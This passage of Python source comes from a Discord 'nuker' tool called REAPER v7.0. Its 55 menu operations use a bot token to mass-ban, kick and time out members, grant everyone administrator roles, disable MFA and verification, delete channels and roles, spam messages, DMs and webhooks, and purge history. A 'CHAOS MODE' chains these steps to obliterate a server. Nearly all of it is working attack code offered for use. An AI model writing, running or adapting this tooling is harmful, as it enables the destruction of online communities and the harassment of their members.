            err("No webhooks found. Create some with op #14 first"); return
        items = [(wh["id"], wh["token"], msg, wh_name) for wh in webhooks for _ in range(count)]
        info(f"Sending {len(items)} msgs via {len(webhooks)} webhooks...")
        async def fn(sess, item):
            wh_id, token, m, name = item
            st, _ = await apost(sess, f"/webhooks/{wh_id}/{token}",
                                {"content": m, "username": name})
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(items, fn) if r)
        log(f"Sent {n}/{len(items)} webhook messages")

def op_webhook_spam():
    msg     = _input_required("Message: ")
    wh_name = _input_required("Webhook display name: ")
    count   = _input_int_required("Messages per webhook: ")
    run(_op21(msg, wh_name, count))

# ── 22. Give admin to all members ────────────────────────────────────────────
async def _op22(role_name):
    sess = await _make_sess()
    async with sess:
        st, role = await apost(sess, f"/guilds/{GUILD_ID}/roles",
                               {"name": role_name, "permissions": "8", "color": 0xFF0000})
        if st != 200:
            err(f"Failed to create role (status {st})"); return
        role_id = role["id"]
        members = await _get_members(sess)
        info(f"Giving role '{role_name}' to {len(members)} members...")
        async def fn(sess, m):
            uid = m["user"]["id"]
            st2, _ = await aput(sess, f"/guilds/{GUILD_ID}/members/{uid}/roles/{role_id}")
            return st2 in (200, 204)
        n = sum(1 for r in await arun_parallel(members, fn) if r)
        log(f"Given admin role to {n}/{len(members)} members")

def op_give_admin():
    role_name = _input_required("Admin role name: ")
    run(_op22(role_name))

# ── 23. Remove @everyone perms ───────────────────────────────────────────────
async def _op23():
    sess = await _make_sess()
    async with sess:
        roles = await _get_roles(sess)
        everyone = next((r for r in roles if r["name"] == "@everyone"), None)
        if not everyone:
            err("@everyone role not found"); return
        st, _ = await apatch(sess, f"/guilds/{GUILD_ID}/roles/{everyone['id']}",
                             {"permissions": "0"})
        log("Stripped @everyone permissions" if st == 200 else f"Failed (status {st})",
            G if st == 200 else R)

def op_remove_everyone_perms(): run(_op23())

# ── 24. Ban all members ───────────────────────────────────────────────────────
async def _op24():
    sess = await _make_sess()
    async with sess:
        bot_id  = await _bot_id(sess)
        members = await _get_members(sess)
        targets = [m for m in members
                   if not m["user"].get("bot") and m["user"]["id"] != bot_id]
        if not targets:
            warn("No members to ban"); return
        info(f"Banning {len(targets)} members...")
        async def fn(sess, m):
            uid = m["user"]["id"]
            st, _ = await aput(sess, f"/guilds/{GUILD_ID}/bans/{uid}",
                               {"delete_message_days": 7})
            if st in (200, 204):
                log(f"Banned: {m['user']['username']}"); return True
        n = sum(1 for r in await arun_parallel(targets, fn, workers=5) if r)
        log(f"Banned {n}/{len(targets)} members")

def op_ban_all(): run(_op24())

# ── 25. Kick all members ──────────────────────────────────────────────────────
async def _op25():
    sess = await _make_sess()
    async with sess:
        bot_id  = await _bot_id(sess)
        members = await _get_members(sess)
        targets = [m for m in members
                   if not m["user"].get("bot") and m["user"]["id"] != bot_id]
        if not targets:
            warn("No members to kick"); return
        info(f"Kicking {len(targets)} members...")
        async def fn(sess, m):
            uid = m["user"]["id"]
            st, _ = await adelete(sess, f"/guilds/{GUILD_ID}/members/{uid}")
            if st in (200, 204):
                log(f"Kicked: {m['user']['username']}"); return True
        n = sum(1 for r in await arun_parallel(targets, fn, workers=5) if r)
        log(f"Kicked {n}/{len(targets)} members")

def op_kick_all(): run(_op25())

# ── 26. Timeout all members ───────────────────────────────────────────────────
async def _op26(days):
    until = time.strftime("%Y-%m-%dT%H:%M:%S.000Z",
                          time.gmtime(time.time() + days * 86400))
    sess = await _make_sess()
    async with sess:
        members = await _get_members(sess)
        async def fn(sess, m):
            uid = m["user"]["id"]
            st, _ = await apatch(sess, f"/guilds/{GUILD_ID}/members/{uid}",
                                 {"communication_disabled_until": until})
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(members, fn) if r)
        log(f"Timed out {n} members for {days} days")

def op_timeout_all():
    days = _input_int_required("Days (1-28): ")
    run(_op26(min(days, 28)))

# ── 27. Remove all timeouts ───────────────────────────────────────────────────
async def _op27():
    sess = await _make_sess()
    async with sess:
        members = await _get_members(sess)
        async def fn(sess, m):
            uid = m["user"]["id"]
            st, _ = await apatch(sess, f"/guilds/{GUILD_ID}/members/{uid}",
                                 {"communication_disabled_until": None})
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(members, fn) if r)
        log(f"Removed timeout from {n} members")

def op_remove_timeout(): run(_op27())

# ── 28. Ghost ban (ban + unban) ───────────────────────────────────────────────
async def _op28():
    sess = await _make_sess()
    async with sess:
        bot_id  = await _bot_id(sess)
        members = await _get_members(sess)
        targets = [m for m in members
                   if not m["user"].get("bot") and m["user"]["id"] != bot_id]
        async def fn(sess, m):
            uid = m["user"]["id"]
            await aput(sess, f"/guilds/{GUILD_ID}/bans/{uid}")
            await asyncio.sleep(0.1)
            await adelete(sess, f"/guilds/{GUILD_ID}/bans/{uid}")
            return True
        await arun_parallel(targets, fn, workers=5)
        log(f"Ghost-banned {len(targets)} members")

def op_ban_unban(): run(_op28())

# ── 29. Unban all ─────────────────────────────────────────────────────────────
async def _op29():
    sess = await _make_sess()
    async with sess:
        bans = await _get_bans(sess)
        if not bans:
            warn("No bans found"); return
        info(f"Unbanning {len(bans)} members...")
        async def fn(sess, ban):
            uid = ban["user"]["id"]
            st, _ = await adelete(sess, f"/guilds/{GUILD_ID}/bans/{uid}")
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(bans, fn) if r)
        log(f"Unbanned {n}/{len(bans)} members")

def op_unban_all(): run(_op29())

# ── 30. Change all nicknames ──────────────────────────────────────────────────
async def _op30(nick):
    sess = await _make_sess()
    async with sess:
        members = await _get_members(sess)
        async def fn(sess, m):
            uid = m["user"]["id"]
            st, _ = await apatch(sess, f"/guilds/{GUILD_ID}/members/{uid}", {"nick": nick})
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(members, fn) if r)
        log(f"Changed nicknames for {n} members")

def op_change_nicks():
    nick = _input_required("New nickname for everyone: ")
    run(_op30(nick))

# ── 31. Strip roles from all members ─────────────────────────────────────────
async def _op31():
    sess = await _make_sess()
    async with sess:
        members = await _get_members(sess)
        async def fn(sess, m):
            uid = m["user"]["id"]
            st, _ = await apatch(sess, f"/guilds/{GUILD_ID}/members/{uid}", {"roles": []})
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(members, fn) if r)
        log(f"Stripped roles from {n} members")

def op_strip_roles(): run(_op31())

# ── 32. Spam admin roles to all ───────────────────────────────────────────────
async def _op32(role_name, count):
    sess = await _make_sess()
    async with sess:
        role_ids = []
        async def create_role(sess, _):
            st, r = await apost(sess, f"/guilds/{GUILD_ID}/roles",
                                {"name": role_name, "permissions": "8",
                                 "color": random.randint(0, 0xFFFFFF)})
            if st == 200:
                role_ids.append(r["id"]); return True
        await arun_parallel(list(range(count)), create_role)
        members = await _get_members(sess)
        async def assign(sess, m):
            uid = m["user"]["id"]
            for rid in role_ids:
                await aput(sess, f"/guilds/{GUILD_ID}/members/{uid}/roles/{rid}")
            return True
        n = sum(1 for r in await arun_parallel(members, assign) if r)
        log(f"Assigned {len(role_ids)} admin roles to {n} members")

def op_spam_admin_roles():
    role_name = _input_required("Role name: ")
    count     = _input_int_required("How many roles to create: ")
    run(_op32(role_name, count))

# ── 33. Rename server ─────────────────────────────────────────────────────────
async def _op33(name):
    sess = await _make_sess()
    async with sess:
        st, _ = await apatch(sess, f"/guilds/{GUILD_ID}", {"name": name})
        log(f"Server renamed to: {name}" if st == 200 else f"Failed (status {st})",
            G if st == 200 else R)

def op_rename_server():
    name = _input_required("New server name: ")
    run(_op33(name))

# ── 34. Spam server name ──────────────────────────────────────────────────────
async def _op34(names, count, interval):
    sess = await _make_sess()
    async with sess:
        for i in range(count):
            name = names[i % len(names)]
            st, _ = await apatch(sess, f"/guilds/{GUILD_ID}", {"name": name})
            if st == 200:
                log(f"Name → {name}")
            await asyncio.sleep(interval)
    log("Server name spam complete")

def op_spam_server_name():
    raw      = _input_required("Names (comma-separated): ")
    names    = [n.strip() for n in raw.split(",") if n.strip()]
    count    = _input_int_required("Change count: ")
    interval = float(_input_required("Interval in seconds (e.g. 1): "))
    run(_op34(names, count, interval))

# ── 35. Change server description ────────────────────────────────────────────
async def _op35(desc):
    sess = await _make_sess()
    async with sess:
        st, _ = await apatch(sess, f"/guilds/{GUILD_ID}", {"description": desc})
        log("Description updated" if st == 200 else f"Failed (status {st})",
            G if st == 200 else R)

def op_change_description():
    desc = _input_required("New description: ")
    run(_op35(desc))

# ── 36. Change verification level ────────────────────────────────────────────
async def _op36(lvl):
    sess = await _make_sess()
    async with sess:
        st, _ = await apatch(sess, f"/guilds/{GUILD_ID}", {"verification_level": lvl})
        log(f"Verification → {lvl}" if st == 200 else f"Failed (status {st})",
            G if st == 200 else R)

def op_change_verification():
    print(f"{C}  0=None  1=Low  2=Medium  3=High  4=Highest{RS}")
    lvl = _input_int_required("Level (0-4): ")
    run(_op36(lvl))

# ── 37. Change content filter ─────────────────────────────────────────────────
async def _op37(lvl):
    sess = await _make_sess()
    async with sess:
        st, _ = await apatch(sess, f"/guilds/{GUILD_ID}", {"explicit_content_filter": lvl})
        log(f"Content filter → {lvl}" if st == 200 else f"Failed (status {st})",
            G if st == 200 else R)

def op_change_content_filter():
    print(f"{C}  0=Disabled  1=No-role members  2=Everyone{RS}")
    lvl = _input_int_required("Level (0-2): ")
    run(_op37(lvl))

# ── 38. Disable system channel ────────────────────────────────────────────────
async def _op38():
    sess = await _make_sess()
    async with sess:
        st, _ = await apatch(sess, f"/guilds/{GUILD_ID}", {"system_channel_id": None})
        log("System channel disabled" if st == 200 else f"Failed (status {st})",
            G if st == 200 else R)

def op_disable_system_channel(): run(_op38())

# ── 39. Change AFK channel ────────────────────────────────────────────────────
async def _op39(timeout_sec):
    sess = await _make_sess()
    async with sess:
        channels = [c for c in await _get_channels(sess) if c.get("type") == 2]
        if not channels:
            err("No voice channels found"); return
        st, _ = await apatch(sess, f"/guilds/{GUILD_ID}",
                             {"afk_channel_id": channels[0]["id"],
                              "afk_timeout": timeout_sec})
        log(f"AFK set to #{channels[0]['name']} ({timeout_sec}s)" if st == 200
            else f"Failed (status {st})", G if st == 200 else R)

def op_change_afk():
    print(f"{C}  Timeout options: 60, 300, 900, 1800, 3600{RS}")
    t = _input_int_required("AFK timeout (seconds): ")
    run(_op39(t))

# ── 40. Disable MFA ───────────────────────────────────────────────────────────
async def _op40():
    sess = await _make_sess()
    async with sess:
        st, _ = await apatch(sess, f"/guilds/{GUILD_ID}", {"mfa_level": 0})
        log("MFA disabled" if st == 200 else f"Failed (status {st})",
            G if st == 200 else R)

def op_disable_mfa(): run(_op40())

# ── 41. Rename all channels ───────────────────────────────────────────────────
async def _op41(name):
    sess = await _make_sess()
    async with sess:
        channels = await _get_channels(sess)
        async def fn(sess, ch):
            st, _ = await apatch(sess, f"/channels/{ch['id']}", {"name": name})
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(channels, fn) if r)
        log(f"Renamed {n} channels to '{name}'")

def op_rename_all_channels():
    name = _input_required("New name for all channels: ")
    run(_op41(name))

# ── 42. Rename all roles ──────────────────────────────────────────────────────
async def _op42(name):
    sess = await _make_sess()
    async with sess:
        roles = [r for r in await _get_roles(sess)
                 if not r.get("managed") and r["name"] != "@everyone"]
        async def fn(sess, role):
            st, _ = await apatch(sess, f"/guilds/{GUILD_ID}/roles/{role['id']}", {"name": name})
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(roles, fn) if r)
        log(f"Renamed {n} roles to '{name}'")

def op_rename_all_roles():
    name = _input_required("New name for all roles: ")
    run(_op42(name))

# ── 43. Reset channel permissions ────────────────────────────────────────────
async def _op43():
    sess = await _make_sess()
    async with sess:
        channels = await _get_channels(sess)
        roles    = await _get_roles(sess)
        everyone = next((r for r in roles if r["name"] == "@everyone"), None)
        if not everyone:
            err("@everyone not found"); return
        eid = everyone["id"]
        async def fn(sess, ch):
            await adelete(sess, f"/channels/{ch['id']}/permissions/{eid}")
            return True
        await arun_parallel(channels, fn)
        log("Reset @everyone overrides on all channels")

def op_reset_channel_perms(): run(_op43())

# ── 44. Lockdown server ───────────────────────────────────────────────────────
async def _op44():
    sess = await _make_sess()
    async with sess:
        channels = [c for c in await _get_channels(sess) if c.get("type") == 0]
        roles    = await _get_roles(sess)
        everyone = next((r for r in roles if r["name"] == "@everyone"), None)
        if not everyone:
            err("@everyone not found"); return
        eid = everyone["id"]
        async def fn(sess, ch):
            st, _ = await aput(sess, f"/channels/{ch['id']}/permissions/{eid}",
                               {"id": eid, "type": 0, "deny": "2048", "allow": "0"})
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(channels, fn) if r)
        log(f"Locked {n} channels (send message denied for @everyone)")

def op_lockdown(): run(_op44())

# ── 45. Unlock server ─────────────────────────────────────────────────────────
async def _op45():
    sess = await _make_sess()
    async with sess:
        channels = [c for c in await _get_channels(sess) if c.get("type") == 0]
        roles    = await _get_roles(sess)
        everyone = next((r for r in roles if r["name"] == "@everyone"), None)
        if not everyone:
            err("@everyone not found"); return
        eid = everyone["id"]
        async def fn(sess, ch):
            st, _ = await aput(sess, f"/channels/{ch['id']}/permissions/{eid}",
                               {"id": eid, "type": 0, "allow": "2048", "deny": "0"})
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(channels, fn) if r)
        log(f"Unlocked {n} channels")

def op_unlock(): run(_op45())

# ── 46. Rainbow role colors ───────────────────────────────────────────────────
async def _op46():
    sess = await _make_sess()
    async with sess:
        roles = [r for r in await _get_roles(sess)
                 if not r.get("managed") and r["name"] != "@everyone"]
        if not roles:
            warn("No roles"); return
        async def fn(sess, role):
            new_color = random.randint(0, 0xFFFFFF)
            st, _ = await apatch(sess, f"/guilds/{GUILD_ID}/roles/{role['id']}",
                                 {"color": new_color})
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(roles, fn) if r)
        log(f"Randomized colors for {n} roles")

def op_rainbow_roles(): run(_op46())

# ── 47. ZGHAB — channels + spam ───────────────────────────────────────────────
async def _op47(room_name, rooms, msg, msg_count):
    created = []
    items   = [room_name] * rooms
    async def create_fn(sess, n):
        st, ch = await apost(sess, f"/guilds/{GUILD_ID}/channels",
                             {"name": n, "type": 0})
        if st == 201:
            created.append(ch["id"])
            log(f"Created: #{n}"); return True
    await arun_parallel(items, create_fn)

    info(f"Spamming {len(created)} channels ({msg_count} msgs each)...")
    pairs = [(ch_id, msg) for ch_id in created for _ in range(msg_count)]
    async def spam_fn(sess, item):
        ch_id, m = item
        st, _ = await apost(sess, f"/channels/{ch_id}/messages", {"content": m})
        return st == 200
    n = sum(1 for r in await arun_parallel(pairs, spam_fn) if r)
    log(f"ZGHAB complete — {len(created)} channels, {n} messages sent")

def op_zghab():
    room_name = _input_required("Channel name: ")
    rooms     = _input_int_required("How many channels: ")
    msg       = _input_required("Spam message: ")
    msg_count = _input_int_required("Messages per channel: ")
    run(_op47(room_name, rooms, msg, msg_count))

# ── 48. ZGHAB voice ───────────────────────────────────────────────────────────
async def _op48(name, count):
    items = [name] * count
    async def fn(sess, n):
        st, _ = await apost(sess, f"/guilds/{GUILD_ID}/channels",
                            {"name": n, "type": 2})
        return st == 201
    n = sum(1 for r in await arun_parallel(items, fn) if r)
    log(f"Created {n}/{count} voice channels")

def op_zghab_voice():
    name  = _input_required("Voice channel name: ")
    count = _input_int_required("Count: ")
    run(_op48(name, count))

# ── 49. ZGHAB roles ───────────────────────────────────────────────────────────
async def _op49(name, count, perms):
    role_ids = []
    async def create_role(sess, _):
        st, r = await apost(sess, f"/guilds/{GUILD_ID}/roles",
                            {"name": name, "color": random.randint(0, 0xFFFFFF),
                             "permissions": perms})
        if st == 200:
            role_ids.append(r["id"]); return True
    await arun_parallel(list(range(count)), create_role)

    sess = await _make_sess()
    async with sess:
        members = await _get_members(sess)
    async def assign(sess, m):
        uid = m["user"]["id"]
        for rid in role_ids:
            await aput(sess, f"/guilds/{GUILD_ID}/members/{uid}/roles/{rid}")
        return True
    n = sum(1 for r in await arun_parallel(members, assign) if r)
    log(f"ZGHAB roles: {len(role_ids)} roles → {n} members")

def op_zghab_roles():
    name  = _input_required("Role name: ")
    count = _input_int_required("How many roles: ")
    print(f"{C}  Permissions: 8=Admin | 0=None{RS}")
    perms = _input_required("Permissions: ")
    run(_op49(name, count, perms))

# ── 50. Spam all channels (message) ──────────────────────────────────────────
async def _op50(msg, count):
    sess = await _make_sess()
    async with sess:
        channels = [c for c in await _get_channels(sess) if c.get("type") == 0]
        if not channels:
            err("No text channels"); return
        pairs = [(ch["id"], msg) for ch in channels for _ in range(count)]
        async def fn(sess, item):
            st, _ = await apost(sess, f"/channels/{item[0]}/messages",
                                {"content": item[1]})
            return st == 200
        n = sum(1 for r in await arun_parallel(pairs, fn) if r)
        log(f"Sent {n}/{len(pairs)} messages across {len(channels)} channels")

def op_spam_name_all():
    msg   = _input_required("Message: ")
    count = _input_int_required("Times per channel: ")
    run(_op50(msg, count))

# ── 51. Purge messages ────────────────────────────────────────────────────────
async def _op51(batches):
    sess = await _make_sess()
    async with sess:
        channels = [c for c in await _get_channels(sess) if c.get("type") == 0]
        if not channels:
            err("No text channels"); return
        total = 0
        async def purge_ch(sess, ch):
            ch_id = ch["id"]
            deleted = 0
            for _ in range(batches):
                msgs = await _get_messages(sess, ch_id, 100)
                if not msgs:
                    break
                ids = [m["id"] for m in msgs]
                cutoff = int((time.time() - 14 * 86400) * 1000 - 1420070400000) << 22
                ids = [i for i in ids if int(i) > cutoff]
                if not ids:
                    break
                if len(ids) == 1:
                    st, _ = await adelete(sess, f"/channels/{ch_id}/messages/{ids[0]}")
                    if st in (200, 204): deleted += 1
                else:
                    st, _ = await apost(sess, f"/channels/{ch_id}/messages/bulk-delete",
                                       {"messages": ids[:100]})
                    if st == 204: deleted += len(ids[:100])
                await asyncio.sleep(1)
            return deleted
        results = await arun_parallel(channels, purge_ch)
        total = sum(r for r in results if isinstance(r, int))
        log(f"Purged ~{total} messages across {len(channels)} channels")

def op_purge_messages():
    batches = _input_int_required("Batches per channel (100 msgs each): ")
    run(_op51(batches))

# ── 52. Server info ───────────────────────────────────────────────────────────
async def _op52():
    sess = await _make_sess()
    async with sess:
        st, guild = await aget(sess, f"/guilds/{GUILD_ID}?with_counts=true")
        if st != 200:
            err(f"Failed to fetch info (status {st})"); return
        st2, bot  = await aget(sess, "/users/@me")
        channels  = await _get_channels(sess)
        roles     = await _get_roles(sess)
        emojis    = await _get_emojis(sess)
        invites   = await _get_invites(sess)
        bans      = await _get_bans(sess)

        print(f"\n{R}{B}{'█'*55}")
        print(f"  SERVER RECON")
        print(f"{'█'*55}{RS}")
        print(f"  Name        : {W}{guild.get('name')}{RS}")
        print(f"  ID          : {W}{guild.get('id')}{RS}")
        print(f"  Members     : {W}{guild.get('approximate_member_count','?')}{RS}")
        print(f"  Online      : {W}{guild.get('approximate_presence_count','?')}{RS}")
        print(f"  Channels    : {W}{len(channels)}{RS}")
        print(f"  Roles       : {W}{len(roles)}{RS}")
        print(f"  Emojis      : {W}{len(emojis)}{RS}")
        print(f"  Invites     : {W}{len(invites)}{RS}")
        print(f"  Bans        : {W}{len(bans)}{RS}")
        print(f"  Boost Tier  : {W}{guild.get('premium_tier','?')}{RS}")
        print(f"  Boosts      : {W}{guild.get('premium_subscription_count','?')}{RS}")
        if st2 == 200:
            print(f"  Bot         : {W}{bot.get('username')}#{bot.get('discriminator','0')}{RS}")
            print(f"  Bot ID      : {W}{bot.get('id')}{RS}")
        print(f"{R}{B}{'█'*55}{RS}\n")

def op_server_info(): run(_op52())

# ── 53. Server RE dump ────────────────────────────────────────────────────────
async def _op53():
    sess = await _make_sess()
    async with sess:
        channels = await _get_channels(sess)
        roles    = await _get_roles(sess)
        emojis   = await _get_emojis(sess)
        invites  = await _get_invites(sess)

        print(f"\n{C}{B}{'═'*55}")
        print(f"  REVERSE ENGINEERING DUMP")
        print(f"{'═'*55}{RS}")

        print(f"\n{Y}[ ROLES — {len(roles)} ]{RS}")
        for r in sorted(roles, key=lambda x: x.get("position", 0), reverse=True):
            perms = int(r.get("permissions", "0"))
            admin = " [ADMIN]" if perms & 8 else ""
            mgd   = " [BOT]"  if r.get("managed") else ""
            print(f"  pos={r.get('position',0):>3}  {r['name']:<30}{R}{admin}{C}{mgd}{RS}")

        print(f"\n{Y}[ CHANNELS — {len(channels)} ]{RS}")
        cats = {c["id"]: c["name"] for c in channels if c.get("type") == 4}
        for ch in sorted(channels, key=lambda x: x.get("position", 0)):
            t = {0:"TEXT",2:"VOICE",4:"CATEG",13:"STAGE",15:"FORUM"}.get(ch.get("type"), "???")
            parent = cats.get(ch.get("parent_id", ""), "")
            parent_str = f" [{parent}]" if parent else ""
            print(f"  {t:<6} {ch['id']}  #{ch['name']:<28}{C}{parent_str}{RS}")

        print(f"\n{Y}[ EMOJIS — {len(emojis)} ]{RS}")
        for e in emojis:
            print(f"  :{e['name']}: — {e['id']}")

        print(f"\n{Y}[ INVITES — {len(invites)} ]{RS}")
        for i in invites:
            print(f"  discord.gg/{i['code']}  uses={i.get('uses',0)}  max={i.get('max_uses',0)}")

        print(f"\n{C}{B}{'═'*55}{RS}")

def op_clone_server(): run(_op53())

# ── 54. Leave server ──────────────────────────────────────────────────────────
async def _op54():
    sess = await _make_sess()
    async with sess:
        st, _ = await adelete(sess, f"/users/@me/guilds/{GUILD_ID}")
        log("Bot left the server" if st in (200, 204) else f"Failed (status {st})",
            G if st in (200, 204) else R)

def op_leave_server():
    confirm = _input_required("Type CONFIRM to leave server: ")
    if confirm == "CONFIRM":
        run(_op54())
    else:
        warn("Cancelled")

# ── 55. CHAOS MODE ────────────────────────────────────────────────────────────
async def _op55(msg, role_name, ch_name, chaos_names):
    warn("CHAOS MODE — Initiating full destruction...")
    sess = await _make_sess()
    async with sess:

        # Phase 1: Mass delete everything
        info("Phase 1: Mass deletion...")
        channels = await _get_channels(sess)
        roles    = [r for r in await _get_roles(sess)
                    if not r.get("managed") and r["name"] != "@everyone"]
        emojis   = await _get_emojis(sess)
        webhooks = await _get_webhooks(sess)

        delete_items = (
            [(f"/channels/{c['id']}",) for c in channels] +
            [(f"/guilds/{GUILD_ID}/roles/{r['id']}",) for r in roles] +
            [(f"/guilds/{GUILD_ID}/emojis/{e['id']}",) for e in emojis] +
            [(f"/webhooks/{w['id']}",) for w in webhooks]
        )
        async def del_fn(sess, item):
            await adelete(sess, item[0]); return True
        await arun_parallel(delete_items, del_fn)
        log("Phase 1 complete")

        # Phase 2: Spam channels + roles
        info("Phase 2: Spam channels and roles...")
        created_channels, created_roles = [], []

        async def create_ch(sess, _):
            st, ch = await apost(sess, f"/guilds/{GUILD_ID}/channels",
                                 {"name": ch_name, "type": 0})
            if st == 201: created_channels.append(ch["id"]); return True

        async def create_role(sess, _):
            st, r = await apost(sess, f"/guilds/{GUILD_ID}/roles",
                                {"name": role_name, "permissions": "8",
                                 "color": random.randint(0, 0xFFFFFF)})
            if st == 200: created_roles.append(r["id"]); return True

        await asyncio.gather(
            arun_parallel(list(range(50)), create_ch),
            arun_parallel(list(range(50)), create_role),
        )
        log(f"Phase 2 — {len(created_channels)} channels, {len(created_roles)} roles")

        # Phase 3: Spam messages
        info(f"Phase 3: Spamming {len(created_channels)} channels...")
        pairs = [(ch_id, msg) for ch_id in created_channels for _ in range(100)]
        async def spam_fn(sess, item):
            st, _ = await apost(sess, f"/channels/{item[0]}/messages",
                                {"content": item[1]})
            return st == 200
        await arun_parallel(pairs, spam_fn)
        log("Phase 3 complete")

        # Phase 4: Server name cycle
        info("Phase 4: Server name spam...")
        for name in chaos_names * 4:
            await apatch(sess, f"/guilds/{GUILD_ID}", {"name": name})
            await asyncio.sleep(1)
        log("Phase 4 complete")

        # Phase 5: Ban everyone
        info("Phase 5: Banning all members...")
        bot_id  = await _bot_id(sess)
        members = await _get_members(sess)
        targets = [m for m in members
                   if not m["user"].get("bot") and m["user"]["id"] != bot_id]
        async def ban_fn(sess, m):
            uid = m["user"]["id"]
            await aput(sess, f"/guilds/{GUILD_ID}/bans/{uid}",
                       {"delete_message_days": 7})
            return True
        await arun_parallel(targets, ban_fn, workers=5)
        log("Phase 5 complete")

    log("CHAOS MODE COMPLETE — Server obliterated", R)

def op_chaos_mode():
    print(f"\n{R}{B}{'█'*50}")
    print(f"  CHAOS MODE — All 5 destruction phases")
    print(f"{'█'*50}{RS}")
    msg        = _input_required("Spam message: ")
    role_name  = _input_required("Role spam name: ")
    ch_name    = _input_required("Channel spam name: ")
    raw_names  = _input_required("Server names cycle (comma-separated): ")
    chaos_names = [n.strip() for n in raw_names.split(",") if n.strip()]
    confirm = _input_required("Type CHAOS to confirm total destruction: ")
    if confirm != "CHAOS":
        warn("Cancelled"); return
    run(_op55(msg, role_name, ch_name, chaos_names))

# ═══════════════════════════════════════════════════════════════════════════════
#  MENU
# ═══════════════════════════════════════════════════════════════════════════════

MENU = [
    # DELETE
    ( 1,  "Delete all channels",              op_delete_channels),
    ( 2,  "Delete all roles",                 op_delete_roles),
    ( 3,  "Delete all categories",            op_delete_categories),
    ( 4,  "Delete all emojis",                op_delete_emojis),
    ( 5,  "Delete all webhooks",              op_delete_webhooks),
    ( 6,  "Delete all stickers",              op_delete_stickers),
    ( 7,  "Delete all threads",               op_delete_threads),
    ( 8,  "Delete all invites",               op_delete_invites),
    # SPAM CREATE
    ( 9,  "Spam text channels",               op_spam_text_channels),
    (10,  "Spam voice channels",              op_spam_voice_channels),
    (11,  "Spam stage channels",              op_spam_stage),
    (12,  "Spam categories",                  op_spam_categories),
    (13,  "Spam roles",                       op_spam_roles),
    (14,  "Spam webhooks",                    op_spam_webhooks),
    (15,  "Spam invite links",                op_spam_invites),
    # SPAM MESSAGES
    (16,  "Spam messages (1 channel)",        op_spam_messages_channel),
    (17,  "Spam messages (all channels)",     op_spam_all_channels),
    (18,  "Spam @everyone",                   op_spam_everyone),
    (19,  "Spam DM all members",              op_spam_dm),
    (20,  "Spam emoji messages",              op_spam_emoji_msg),
    (21,  "Spam via webhooks",                op_webhook_spam),
    # MEMBERS
    (22,  "Give admin role to all",           op_give_admin),
    (23,  "Remove @everyone permissions",     op_remove_everyone_perms),
    (24,  "Ban all members",                  op_ban_all),
    (25,  "Kick all members",                 op_kick_all),
    (26,  "Timeout all members",              op_timeout_all),
    (27,  "Remove all timeouts",              op_remove_timeout),
    (28,  "Ghost ban all members",            op_ban_unban),
    (29,  "Unban all members",                op_unban_all),
    (30,  "Change all nicknames",             op_change_nicks),
    (31,  "Strip all roles from members",     op_strip_roles),
    (32,  "Spam admin roles to all",          op_spam_admin_roles),
    # SERVER SETTINGS
    (33,  "Rename server",                    op_rename_server),
    (34,  "Spam server name",                 op_spam_server_name),
    (35,  "Change server description",        op_change_description),
    (36,  "Change verification level",        op_change_verification),
    (37,  "Change content filter",            op_change_content_filter),
    (38,  "Disable system channel",           op_disable_system_channel),
    (39,  "Change AFK channel",               op_change_afk),
    (40,  "Disable MFA",                      op_disable_mfa),
    # CHANNELS/ROLES
    (41,  "Rename all channels",              op_rename_all_channels),
    (42,  "Rename all roles",                 op_rename_all_roles),
    (43,  "Reset channel permissions",        op_reset_channel_perms),
    (44,  "Lockdown server",                  op_lockdown),
    (45,  "Unlock server",                    op_unlock),
    (46,  "Rainbow role colors",              op_rainbow_roles),
    # POWER OPS
    (47,  "⚡ ZGHAB — channels + spam",        op_zghab),
    (48,  "⚡ ZGHAB — voice channels",          op_zghab_voice),
    (49,  "⚡ ZGHAB — roles",                   op_zghab_roles),
    (50,  "Spam message all channels",        op_spam_name_all),
    # INFO / UTILS
    (51,  "Purge messages (bulk delete)",     op_purge_messages),
    (52,  "Server recon / info",              op_server_info),
    (53,  "Server RE structure dump",         op_clone_server),
    # LEAVE / CHAOS
    (54,  "Leave server",                     op_leave_server),
    (55,  "☠  CHAOS MODE — TOTAL DESTRUCTION", op_chaos_mode),
]

_GROUPS = {
    1:  ("── DELETE ────────────────────────────────────────────", R),
    9:  ("── SPAM CREATE ──────────────────────────────────────", Y),
    16: ("── SPAM MESSAGES ────────────────────────────────────", Y),
    22: ("── MEMBERS ──────────────────────────────────────────", C),
    33: ("── SERVER SETTINGS ──────────────────────────────────", M),
    41: ("── CHANNELS / ROLES ─────────────────────────────────", M),
    47: ("── POWER OPS ────────────────────────────────────────", G),
    51: ("── INFO / UTILS ─────────────────────────────────────", C),
    54: ("── LEAVE / CHAOS ────────────────────────────────────", R),
}

def print_menu():
    print(f"\n{R}{B}{'█'*58}{RS}")
    print(f"{R}{B}  REAPER v7.0  |  100 Workers  |  55 Operations{RS}")
    print(f"{R}{B}{'█'*58}{RS}")
    for num, name, _ in MENU:
        if num in _GROUPS:
            label, col = _GROUPS[num]
            print(f"\n  {col}{B}{label}{RS}")
        danger = any(x in name.lower() for x in ["ban","kick","chaos","☠","leave","destroy"])
        col = R if danger else (G if any(x in name for x in ["Spam","⚡","ZGHAB"]) else W)
        print(f"  {col}{num:>2}. {name}{RS}")
    print(f"\n{R}{B}{'█'*58}{RS}")
    print(f"  {Y}0. Exit{RS}")
    print(f"{R}{B}{'█'*58}{RS}\n")

# ═══════════════════════════════════════════════════════════════════════════════
#  LOGIN + MAIN
# ═══════════════════════════════════════════════════════════════════════════════

async def _login():
    global TOKEN, GUILD_ID, HEADERS

    # Animated banner first
    _animate_banner()

    print(f"{Y}{'─'*55}{RS}")
    print(f"{R}{B}  AUTHENTICATION{RS}")
    print(f"{Y}{'─'*55}{RS}\n")

    while True:
        TOKEN = _input_required("Bot token: ")
        HEADERS = {
            "Authorization": f"Bot {TOKEN}",
            "Content-Type":  "application/json",
            "User-Agent":    "DiscordBot (reaper, 7.0)",
        }
        sess = await _make_sess()
        async with sess:
            st, bot = await aget(sess, "/users/@me")
        if st == 200:
